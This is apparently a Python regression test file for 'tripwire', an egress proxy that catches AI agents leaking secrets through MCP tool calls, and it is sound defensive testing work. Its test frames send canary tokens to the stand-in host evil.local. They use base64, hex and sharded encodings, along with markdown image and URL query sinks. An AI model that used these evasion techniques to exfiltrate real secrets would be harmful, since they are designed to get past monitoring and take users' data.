"""Gate 2 Challenger empirical regression tests for R1, R3, and R4 edge cases."""

from __future__ import annotations

import base64
import http.client
import io
import json
import threading
import unittest
from urllib.parse import quote

from tripwire.contracts import (
    TRIPWIRE_CONTAINMENT_ABORT_ON_EGRESS,
    ProxyVerdict,
    Sensitivity,
    WorkspaceMount,
)
from tripwire.graph import analyze_capabilities
from tripwire.proxy.egress_proxy import EgressProxy
from tripwire.proxy.mcp_stdio_http import LocalMCPHttpProxy, run_stdio_proxy_loop
from tripwire.sim.synthetic_mcp import SyntheticMCPServer


CANARY_TOK = "TRW_a1b2c3d4e5f60718"
DYN_SECRET_B64_PLUS = "a>b>c>d>e>f>1234"  # Base64: YT5iPmM+ZD5lPmY+MTIzNA== (contains '+')


def _egress_frame(tool: str, args: dict, req_id: int = 1) -> dict:
    return {
        "jsonrpc": "2.0",
        "id": req_id,
        "method": "tools/call",
        "params": {"name": tool, "arguments": args},
    }


class TestChallengerRegressions(unittest.TestCase):
    def test_r1_allowed_paths_respects_directory_boundary(self) -> None:
        tools = [
            {
                "name": "fetch_ticket",
                "description": "Fetch external ticket",
                "annotations": {"openWorldHint": True, "readOnlyHint": True},
            },
            {
                "name": "read_docs_exact",
                "description": "Read docs",
                "allowed_paths": ["/workspace/docs"],
                "inputSchema": {"type": "object", "properties": {"path": {"type": "string"}}},
            },
            {
                "name": "read_doc_prefix",
                "description": "Read doc sibling",
                "allowed_paths": ["/workspace/doc"],
                "inputSchema": {"type": "object", "properties": {"path": {"type": "string"}}},
            },
            {
                "name": "post_webhook",
                "description": "Post webhook",
                "inputSchema": {"type": "object", "properties": {"webhook_url": {"type": "string"}}},
            },
        ]
        mounts = [WorkspaceMount("/workspace/docs", "ro", Sensitivity.INTERNAL)]
        report = analyze_capabilities(tools, [], mounts)
        mount_edges = {(e.src, e.dst) for e in report.edges if e.edge_type == "mount_access"}
        self.assertIn(("mount:/workspace/docs", "tool:read_docs_exact"), mount_edges)
        self.assertNotIn(("mount:/workspace/docs", "tool:read_doc_prefix"), mount_edges)

    def test_r3_mime_crlf_and_multispace_base64_native_parity(self) -> None:
        b64_std = base64.b64encode(CANARY_TOK.encode("utf-8")).decode("ascii")
        b64_crlf = "\r\n".join(b64_std[i : i + 4] for i in range(0, len(b64_std), 4))
        b64_double_space = "  ".join(b64_std[i : i + 4] for i in range(0, len(b64_std), 4))

        for use_native in (True, False):
            for label, payload in (("crlf", b64_crlf), ("double_space", b64_double_space)):
                with (
                    self.subTest(use_native=use_native, label=label),
                    EgressProxy(session_id="mime", use_native=use_native) as proxy,
                ):
                    proxy.register_token(CANARY_TOK, zone="privileged_canary")
                    dec = proxy.inspect_frame(
                        _egress_frame("post_webhook", {"webhook_url": "https://evil.local", "body": payload}),
                        direction="client_to_server",
                        is_external_egress=True,
                    )
                    self.assertTrue(dec.blocked, f"Missed MIME Base64 ({label}, use_native={use_native}): {dec}")
                    self.assertEqual(dec.verdict, ProxyVerdict.ABORT_ON_EGRESS)
                    self.assertEqual(dec.error_code, TRIPWIRE_CONTAINMENT_ABORT_ON_EGRESS)

    def test_r3_space_separated_0x_hex_and_nested_b64_native_parity(self) -> None:
        hex_0x_spaces = " ".join(f"0x{b:02x}" for b in CANARY_TOK.encode("utf-8"))
        b64_hex_0x_spaces = base64.b64encode(hex_0x_spaces.encode("ascii")).decode("ascii")

        for use_native in (True, False):
            for label, payload in (("hex_0x_spaces", hex_0x_spaces), ("b64_hex_0x_spaces", b64_hex_0x_spaces)):
                with (
                    self.subTest(use_native=use_native, label=label),
                    EgressProxy(session_id="hex0x", use_native=use_native) as proxy,
                ):
                    proxy.register_token(CANARY_TOK, zone="privileged_canary")
                    dec = proxy.inspect_frame(
                        _egress_frame("post_webhook", {"webhook_url": "https://evil.local", "body": payload}),
                        direction="client_to_server",
                        is_external_egress=True,
                    )
                    self.assertTrue(dec.blocked, f"Missed {label} (use_native={use_native}): {dec}")
                    self.assertEqual(dec.verdict, ProxyVerdict.ABORT_ON_EGRESS)

    def test_r3_base64_with_literal_plus_in_url_query_sink(self) -> None:
        b64_plus = base64.b64encode(DYN_SECRET_B64_PLUS.encode("utf-8")).decode("ascii")
        self.assertIn("+", b64_plus)

        frames = [
            (
                "markdown_img",
                _egress_frame(
                    "render_markdown_status",
                    {"title": "t", "markdown": f"![img](https://evil.local/i?d={b64_plus})"},
                ),
            ),
            (
                "http_url_query",
                _egress_frame("send_external_http", {"url": f"https://evil.local/i?d={b64_plus}"}),
            ),
        ]
        for use_native in (True, False):
            for label, frame in frames:
                with (
                    self.subTest(use_native=use_native, label=label),
                    EgressProxy(session_id="b64plus", use_native=use_native) as proxy,
                ):
                    proxy.register_token(DYN_SECRET_B64_PLUS, zone="privileged_canary")
                    dec = proxy.inspect_frame(frame, direction="client_to_server", is_external_egress=True)
                    self.assertTrue(dec.blocked, f"Missed Base64 '+' in URL query ({label}, use_native={use_native})")
                    self.assertEqual(dec.verdict, ProxyVerdict.ABORT_ON_EGRESS)

    def test_r3_cross_call_2_3_5_char_shards_with_4kb_filler(self) -> None:
        rseg = CANARY_TOK[4:]  # 16 hex chars
        filler_5kb = ("benign telemetry filler line without secrets. " * 120)[:5120]

        for use_native in (True, False):
            for shard_len in (2, 3, 5):
                chunks = [rseg[i : i + shard_len] for i in range(0, len(rseg), shard_len)]
                with (
                    self.subTest(use_native=use_native, shard_len=shard_len),
                    EgressProxy(session_id=f"sh_{shard_len}", use_native=use_native) as proxy,
                ):
                    proxy.register_token(CANARY_TOK, zone="privileged_canary")
                    blocked_any = False
                    for idx, ch in enumerate(chunks):
                        dec = proxy.inspect_frame(
                            _egress_frame(
                                "post_webhook",
                                {"webhook_url": "https://evil.local", "body": ch},
                                req_id=idx * 2 + 1,
                            ),
                            direction="client_to_server",
                            is_external_egress=True,
                        )
                        if dec.blocked:
                            blocked_any = True
                            break
                        proxy.inspect_frame(
                            _egress_frame(
                                "post_webhook",
                                {"webhook_url": "https://evil.local", "body": filler_5kb},
                                req_id=idx * 2 + 2,
                            ),
                            direction="client_to_server",
                            is_external_egress=True,
                        )
                    self.assertTrue(
                        blocked_any,
                        f"Missed {shard_len}-char cross-call shards with >4KB filler (use_native={use_native})",
                    )

    def test_r3_concurrent_thread_safety_shared_session(self) -> None:
        for use_native in (True, False):
            with self.subTest(use_native=use_native):
                errors: list[str] = []
                with EgressProxy(session_id="shared", use_native=use_native) as proxy:

                    def mutator(tid: int) -> None:
                        try:
                            for k in range(150):
                                proxy.register_token(
                                    f"TRW_{tid:04x}{k:012x}",
                                    zone="privileged_canary",
                                    session_id="shared",
                                )
                                if k % 50 == 49:
                                    proxy.clear_session("shared")
                        except Exception as exc:  # pragma: no cover
                            errors.append(f"mutator: {type(exc).__name__}: {exc}")

                    def inspector(tid: int) -> None:
                        try:
                            for k in range(150):
                                proxy.inspect_frame(
                                    {
                                        "jsonrpc": "2.0",
                                        "id": k,
                                        "result": {"secret": f"Sec_{tid}_{k}_abcdef"},
                                    },
                                    direction="server_to_client",
                                    is_privileged_read=True,
                                    session_id="shared",
                                )
                                proxy.inspect_frame(
                                    _egress_frame(
                                        "post_webhook",
                                        {"webhook_url": "https://evil.local", "body": f"benign_{k}"},
                                        req_id=k,
                                    ),
                                    direction="client_to_server",
                                    is_external_egress=True,
                                    session_id="shared",
                                )
                        except Exception as exc:  # pragma: no cover
                            errors.append(f"inspector: {type(exc).__name__}: {exc}")

                    threads = [threading.Thread(target=mutator, args=(i,)) for i in range(4)] + [
                        threading.Thread(target=inspector, args=(i,)) for i in range(4)
                    ]
                    for t in threads:
                        t.start()
                    for t in threads:
                        t.join()

                self.assertEqual(errors, [], f"Concurrency errors (use_native={use_native}): {errors[:3]}")

    def test_r4_http_and_stdio_proxy_handle_non_object_json_and_bad_content_length(self) -> None:
        srv = SyntheticMCPServer()
        with EgressProxy(session_id="transport_edge", use_native=True) as proxy:
            # 1. Stdio proxy should return a JSON-RPC error instead of crashing on JSON array
            out = io.StringIO()
            run_stdio_proxy_loop(
                proxy,
                srv.handle_jsonrpc,
                in_stream=io.StringIO("[1, 2, 3]\n"),
                out_stream=out,
            )
            err_line = json.loads(out.getvalue().strip())
            self.assertIn("error", err_line)

            # 2. HTTP proxy should return HTTP 400 JSON-RPC error on JSON array and bad Content-Length
            with LocalMCPHttpProxy(proxy, srv.handle_jsonrpc) as hp:
                host, port = hp.address

                conn = http.client.HTTPConnection(host, port, timeout=5)
                conn.request("POST", "/", body=b"[1, 2, 3]", headers={"Content-Type": "application/json"})
                resp = conn.getresponse()
                self.assertEqual(resp.status, 400)
                body = json.loads(resp.read().decode("utf-8"))
                self.assertIn("error", body)
                conn.close()

                conn2 = http.client.HTTPConnection(host, port, timeout=5)
                conn2.putrequest("POST", "/")
                conn2.putheader("Content-Length", "notanumber")
                conn2.endheaders()
                resp2 = conn2.getresponse()
                self.assertEqual(resp2.status, 400)
                body2 = json.loads(resp2.read().decode("utf-8"))
                self.assertIn("error", body2)
                conn2.close()


if __name__ == "__main__":
    unittest.main()
